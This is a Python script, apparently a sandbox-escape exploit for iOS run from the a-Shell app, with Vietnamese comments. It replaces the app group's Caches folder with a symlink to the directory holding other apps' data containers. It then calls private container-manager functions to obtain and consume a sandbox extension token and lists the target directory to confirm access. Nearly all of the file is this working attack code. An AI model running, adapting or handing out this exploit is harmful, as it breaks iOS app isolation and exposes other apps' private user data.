#!/usr/bin/env python3
# wqfiles_port.py v5 — fallback container_copy_from_path, quét private frameworks, MCM classes
import ctypes, os, sys, shutil, faulthandler
faulthandler.enable()

def sysctl_str(name):
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.sysctlbyname.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_size_t), ctypes.c_void_p, ctypes.c_size_t]
    size = ctypes.c_size_t(0)
    libc.sysctlbyname(name.encode(), None, ctypes.byref(size), None, 0)
    buf = ctypes.create_string_buffer(size.value)
    libc.sysctlbyname(name.encode(), buf, ctypes.byref(size), None, 0)
    return buf.value.decode(errors="ignore")

def try_load(paths, name):
    for p in paths:
        try:
            lib = ctypes.CDLL(p)
            print(f"[+] {name}: {p}")
            return lib, p
        except OSError:
            pass
    print(f"[!] Không nạp được {name}")
    return None, None

def find_symbol(libs, name):
    for lib, path in libs:
        try:
            fn = getattr(lib, name)
            return lib, fn, path
        except AttributeError:
            continue
    return None, None, None

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
    print("=== WQFiles port v5 ===")
    print(f"target: {target}")
    try:
        print(f"iOS: {sysctl_str('kern.osproductversion')} build {sysctl_str('kern.osversion')} {sysctl_str('hw.machine')}")
    except Exception as e:
        print(f"[!] sysctl: {e}")

    libs = []
    cm, p = try_load([
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/usr/lib/libsystem_containermanager.dylib",
    ], "containermanager")
    if cm: libs.append((cm, p))
    sb, p = try_load([
        "/usr/lib/system/libsystem_sandbox.dylib",
        "/usr/lib/libsystem_sandbox.dylib",
    ], "sandbox")
    if sb: libs.append((sb, p))
    cf, p = try_load(["/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation"], "CoreFoundation")
    if cf: libs.append((cf, p))
    objc, p = try_load(["/usr/lib/libobjc.A.dylib"], "libobjc")
    if objc: libs.append((objc, p))

    private_frameworks = [
        "/System/Library/PrivateFrameworks/ContainerManagerCommon.framework/ContainerManagerCommon",
        "/System/Library/PrivateFrameworks/ContainerManagerUser.framework/ContainerManagerUser",
        "/System/Library/PrivateFrameworks/ContainerManagerSystem.framework/ContainerManagerSystem",
        "/System/Library/PrivateFrameworks/MobileContainerManager.framework/MobileContainerManager",
    ]
    for fw in private_frameworks:
        lib, pp = try_load([fw], os.path.basename(fw))
        if lib: libs.append((lib, pp))

    print("\n[*] Quét symbol quan trọng:")
    wanted = [
        "container_query_create", "container_query_set_class",
        "container_query_set_group_identifiers", "container_query_set_part",
        "container_query_set_transient", "container_query_get_single_result",
        "container_query_free", "container_query_result_get_sandbox_token",
        "container_copy_sandbox_token", "container_copy_from_path",
        "container_copy_path", "container_get_path",
    ]
    found = {}
    for name in wanted:
        lib, fn, path = find_symbol(libs, name)
        if fn:
            found[name] = (lib, fn, path)
            print(f"  YES {name}  <- {os.path.basename(path)}")
        else:
            print(f"  NO  {name}")

    # Prototypes
    if "container_query_create" in found:
        found["container_query_create"][1].restype = ctypes.c_void_p
        found["container_query_create"][1].argtypes = []
    if "container_query_set_class" in found:
        found["container_query_set_class"][1].restype = None
        found["container_query_set_class"][1].argtypes = [ctypes.c_void_p, ctypes.c_uint]
    if "container_query_set_group_identifiers" in found:
        found["container_query_set_group_identifiers"][1].restype = None
        found["container_query_set_group_identifiers"][1].argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    if "container_query_set_part" in found:
        found["container_query_set_part"][1].restype = None
        found["container_query_set_part"][1].argtypes = [ctypes.c_void_p, ctypes.c_uint]
    if "container_query_get_single_result" in found:
        found["container_query_get_single_result"][1].restype = ctypes.c_void_p
        found["container_query_get_single_result"][1].argtypes = [ctypes.c_void_p]
    if "container_query_free" in found:
        found["container_query_free"][1].restype = None
        found["container_query_free"][1].argtypes = [ctypes.c_void_p]
    if "container_query_result_get_sandbox_token" in found:
        found["container_query_result_get_sandbox_token"][1].restype = ctypes.c_char_p
        found["container_query_result_get_sandbox_token"][1].argtypes = [ctypes.c_void_p]
    if "container_copy_sandbox_token" in found:
        found["container_copy_sandbox_token"][1].restype = ctypes.c_char_p
        found["container_copy_sandbox_token"][1].argtypes = [ctypes.c_void_p]
    if "container_copy_from_path" in found:
        found["container_copy_from_path"][1].restype = ctypes.c_void_p
        found["container_copy_from_path"][1].argtypes = [ctypes.c_char_p]
    if "container_get_path" in found:
        found["container_get_path"][1].restype = ctypes.c_char_p
        found["container_get_path"][1].argtypes = [ctypes.c_void_p]
    if "container_copy_path" in found:
        found["container_copy_path"][1].restype = ctypes.c_char_p
        found["container_copy_path"][1].argtypes = [ctypes.c_void_p]

    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # CF / ObjC
    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    objc.objc_getClass.restype = ctypes.c_void_p
    objc.objc_getClass.argtypes = [ctypes.c_char_p]
    objc.sel_registerName.restype = ctypes.c_void_p
    objc.sel_registerName.argtypes = [ctypes.c_char_p]
    oms_addr = ctypes.cast(objc.objc_msgSend, ctypes.c_void_p).value
    def msgSend(restype, *argtypes):
        return ctypes.CFUNCTYPE(restype, *argtypes)(oms_addr)
    msg_dm = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_c  = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_p  = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_u  = msgSend(ctypes.c_char_p, ctypes.c_void_p, ctypes.c_void_p)

    def nsstring(s):
        return cf.CFStringCreateWithCString(None, s.encode(), kCFStringEncodingUTF8)
    def nsarray_one(obj):
        cls = objc.objc_getClass(b"NSArray")
        return msg_c(cls, objc.sel_registerName(b"arrayWithObject:"), obj)

    def group_container_via_foundation(group_id):
        cls = objc.objc_getClass(b"NSFileManager")
        fm = msg_dm(cls, objc.sel_registerName(b"defaultManager"))
        if not fm: return None
        cfstr = nsstring(group_id)
        url = msg_c(fm, objc.sel_registerName(b"containerURLForSecurityApplicationGroupIdentifier:"), cfstr)
        if not url: return None
        nsstr = msg_p(url, objc.sel_registerName(b"path"))
        cpath = msg_u(nsstr, objc.sel_registerName(b"UTF8String"))
        return cpath.decode() if cpath else None

    group_id = "group.AsheKube.a-Shell"
    group_container = group_container_via_foundation(group_id)
    if not group_container:
        print("[!] Không lấy được App Group container")
        sys.exit(3)
    print(f"[+] group_container: {group_container}")

    # Symlink
    caches = os.path.join(group_container, "Library", "Caches")
    print(f"\n[*] Symlink {caches} -> {target}")
    try:
        if os.path.islink(caches) or os.path.exists(caches):
            if os.path.isdir(caches) and not os.path.islink(caches):
                shutil.rmtree(caches)
            else:
                os.unlink(caches)
        os.symlink(target, caches)
        print("[+] symlink OK")
    except Exception as e:
        print(f"[!] symlink failed: {e}")
        sys.exit(4)

    token = None

    # --- Nhánh A: container_query nếu có set_part + result_get_sandbox_token ---
    if "container_query_create" in found and "container_query_set_part" in found and "container_query_result_get_sandbox_token" in found:
        print("\n[*] Nhánh A: container_query (đầy đủ)")
        query = found["container_query_create"][1]()
        if query:
            try:
                found["container_query_set_class"][1](query, 7)
                found["container_query_set_group_identifiers"][1](query, nsarray_one(nsstring(group_id)))
                found["container_query_set_part"][1](query, 3)
                result = found["container_query_get_single_result"][1](query)
                print(f"  result: {result}")
                if result:
                    tok = found["container_query_result_get_sandbox_token"][1](result)
                    print(f"  token: {tok}")
                    if tok: token = tok
            finally:
                found["container_query_free"][1](query)

    # --- Nhánh D: container_copy_from_path ---
    if not token and "container_copy_from_path" in found and "container_copy_sandbox_token" in found:
        print("\n[*] Nhánh D: container_copy_from_path -> copy_sandbox_token")
        copy_from = found["container_copy_from_path"][1]
        copy_tok = found["container_copy_sandbox_token"][1]
        get_path = found["container_get_path"][1] if "container_get_path" in found else None
        copy_path = found["container_copy_path"][1] if "container_copy_path" in found else None

        test_paths = [
            ("caches_symlink", caches),
            ("target", target),
            ("group_container", group_container),
            ("group_library", os.path.join(group_container, "Library")),
        ]
        for label, pth in test_paths:
            print(f"\n  -- {label}: {pth}")
            try:
                c = copy_from(pth.encode())
                print(f"     container: {c}")
                if not c:
                    continue
                if get_path:
                    gp = get_path(c)
                    print(f"     get_path: {gp}")
                if copy_path:
                    cp = copy_path(c)
                    print(f"     copy_path: {cp}")
                tok = copy_tok(c)
                print(f"     token: {tok[:60] if tok else None}")
                if tok:
                    token = tok
                    break
            except Exception as e:
                print(f"     lỗi: {e}")

    # --- Consume token ---
    handle = -1
    if token:
        print(f"\n[+] Token: {token[:60]!r}...")
        handle = sb.sandbox_extension_consume(token)
        print(f"[+] handle: {handle}")
        if handle < 0:
            print("[!] consume thất bại")
    else:
        print("\n[!] Không lấy được token")

    # --- Test truy cập ---
    print(f"\n[*] Kiểm tra truy cập: {target}")
    try:
        items = os.listdir(target)
        print(f"[+] THÀNH CÔNG: {len(items)} mục")
        for it in items[:10]:
            print(f"  {it}")
    except Exception as e:
        print(f"[!] Không truy cập được: {e}")

    # --- Quét Obj-C class prefix MCM ---
    print("\n[*] Obj-C class prefix MCM:")
    try:
        objc.objc_getClassList.restype = ctypes.c_int
        objc.objc_getClassList.argtypes = [ctypes.c_void_p, ctypes.c_int]
        cgn_addr = ctypes.cast(objc.class_getName, ctypes.c_void_p).value
        class_getName = ctypes.CFUNCTYPE(ctypes.c_char_p, ctypes.c_void_p)(cgn_addr)
        count = objc.objc_getClassList(None, 0)
        buf = (ctypes.c_void_p * count)()
        objc.objc_getClassList(buf, count)
        mcm = []
        for i in range(count):
            nm = class_getName(buf[i])
            if nm:
                n = nm.decode(errors="ignore")
                if n.startswith("MCM") or "MCM" in n:
                    mcm.append(n)
        print(f"[+] {len(mcm)} class:")
        for n in mcm[:120]:
            print(f"  {n}")
    except Exception as e:
        print(f"[!] class scan lỗi: {e}")

if __name__ == "__main__":
    main()
